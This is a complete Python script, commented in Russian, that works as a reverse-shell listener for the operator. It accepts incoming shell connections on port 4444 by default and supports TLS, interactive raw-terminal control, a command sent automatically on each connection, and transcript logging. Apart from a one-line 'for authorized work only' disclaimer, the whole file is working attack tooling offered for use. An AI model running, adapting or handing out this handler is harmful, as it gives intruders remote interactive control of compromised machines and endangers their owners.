#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
handler.py - приемник обратных оболочек (сторона оператора).

Слушает TCP, принимает сессии, держит локальный терминал в raw-режиме,
чтобы можно было руками вбивать команды в удаленный шелл.
Опционально: TLS, автоотправка команды при подключении, запись транскрипта.

Только для авторизованных работ. Python 3.8+, только стандартная библиотека.
"""

import argparse
import errno
import os
import select
import socket
import ssl
import sys
import threading

try:
    import termios
    import tty
except ImportError:
    termios = None
    tty = None

WRITE_LOCK = threading.Lock()


def log(msg):
    with WRITE_LOCK:
        sys.stdout.write("[handler] " + msg + "\n")
        sys.stdout.flush()


def build_server_ssl(args):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.load_cert_chain(args.tls_cert, args.tls_key)
    return ctx


def handle(conn, addr, args, logfile, session_id):
    log("сессия " + str(session_id) + ": соединение от " + str(addr[0]) + ":" + str(addr[1]))
    if args.exec_cmd:
        try:
            conn.sendall((args.exec_cmd + "\n").encode("utf-8", "replace"))
        except OSError as exc:
            log("ошибка отправки стартовой команды: " + str(exc))

    stdin_open = sys.stdin is not None and not sys.stdin.closed
    old_attrs = None
    if stdin_open and sys.stdin.isatty() and args.raw and termios is not None:
        try:
            old_attrs = termios.tcgetattr(sys.stdin.fileno())
            tty.setraw(sys.stdin.fileno())
        except Exception:
            old_attrs = None

    try:
        while True:
            watch = [conn]
            if stdin_open:
                watch.append(sys.stdin)
            try:
                ready, _, _ = select.select(watch, [], [], 0.5)
            except OSError as exc:
                if exc.errno == errno.EINTR:
                    continue
                log("select: " + str(exc))
                break
            if conn in ready:
                try:
                    data = conn.recv(4096)
                except OSError as exc:
                    log("чтение из сокета: " + str(exc))
                    break
                if not data:
                    break
                with WRITE_LOCK:
                    sys.stdout.buffer.write(data)
                    sys.stdout.buffer.flush()
                if logfile:
                    logfile.write(data)
                    logfile.flush()
            if stdin_open and sys.stdin in ready:
                try:
                    out = os.read(sys.stdin.fileno(), 4096)
                except OSError:
                    out = b""
                if not out:
                    stdin_open = False
                    continue
                try:
                    conn.sendall(out)
                except OSError as exc:
                    log("отправка в сокет: " + str(exc))
                    break
    finally:
        if old_attrs is not None:
            try:
                termios.tcsetattr(sys.stdin.fileno(), termios.TCSADRAIN, old_attrs)
            except Exception:
                pass
        try:
            conn.close()
        except OSError:
            pass
        log("сессия " + str(session_id) + ": закрыта")


def main(argv=None):
    p = argparse.ArgumentParser(
        prog="handler.py",
        description="Приемник обратных оболочек (сторона оператора).",
    )
    p.add_argument("-l", "--listen", default="0.0.0.0", help="адрес прослушивания")
    p.add_argument("-p", "--port", type=int, default=4444, help="порт прослушивания")
    p.add_argument("--tls", action="store_true", help="обслуживать TLS")
    p.add_argument("--tls-cert", default="cert.pem", help="сертификат сервера")
    p.add_argument("--tls-key", default="key.pem", help="ключ сервера")
    p.add_argument("-c", "--exec-cmd", dest="exec_cmd",
                   help="команда, отправленная сразу после подключения")
    p.add_argument("--raw", dest="raw", action="store_true", default=True,
                   help="raw-режим локального терминала (по умолчанию)")
    p.add_argument("--no-raw", dest="raw", action="store_false",
                   help="не трогать локальный терминал")
    p.add_argument("--log", dest="logfile", help="файл для сохранения транскрипта")
    p.add_argument("--max-sessions", type=int, default=0,
                   help="максимум одновременных сессий (0 = без лимита)")
    args = p.parse_args(argv)

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind((args.listen, args.port))
    except OSError as exc:
        log("не удалось занять " + args.listen + ":" + str(args.port) + " - " + str(exc))
        return 1
    srv.listen(8)
    log("слушаю " + args.listen + ":" + str(args.port))

    ctx = build_server_ssl(args) if args.tls else None
    logfile = open(args.logfile, "ab", buffering=0) if args.logfile else None
    counter = [0]
    try:
        while True:
            try:
                conn, addr = srv.accept()
            except KeyboardInterrupt:
                break
            except OSError as exc:
                log("accept: " + str(exc))
                continue
            if ctx is not None:
                try:
                    conn = ctx.wrap_socket(conn, server_side=True)
                except (ssl.SSLError, OSError) as exc:
                    log("TLS-handshake: " + str(exc))
                    try:
                        conn.close()
                    except OSError:
                        pass
                    continue
            counter[0] += 1
            if args.max_sessions and counter[0] > args.max_sessions:
                log("достигнут лимит сессий")
                try:
                    conn.close()
                except OSError:
                    pass
                continue
            t = threading.Thread(target=handle, args=(conn, addr, args, logfile, counter[0]))
            t.daemon = True
            t.start()
    finally:
        try:
            srv.close()
        except OSError:
            pass
        if logfile:
            logfile.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
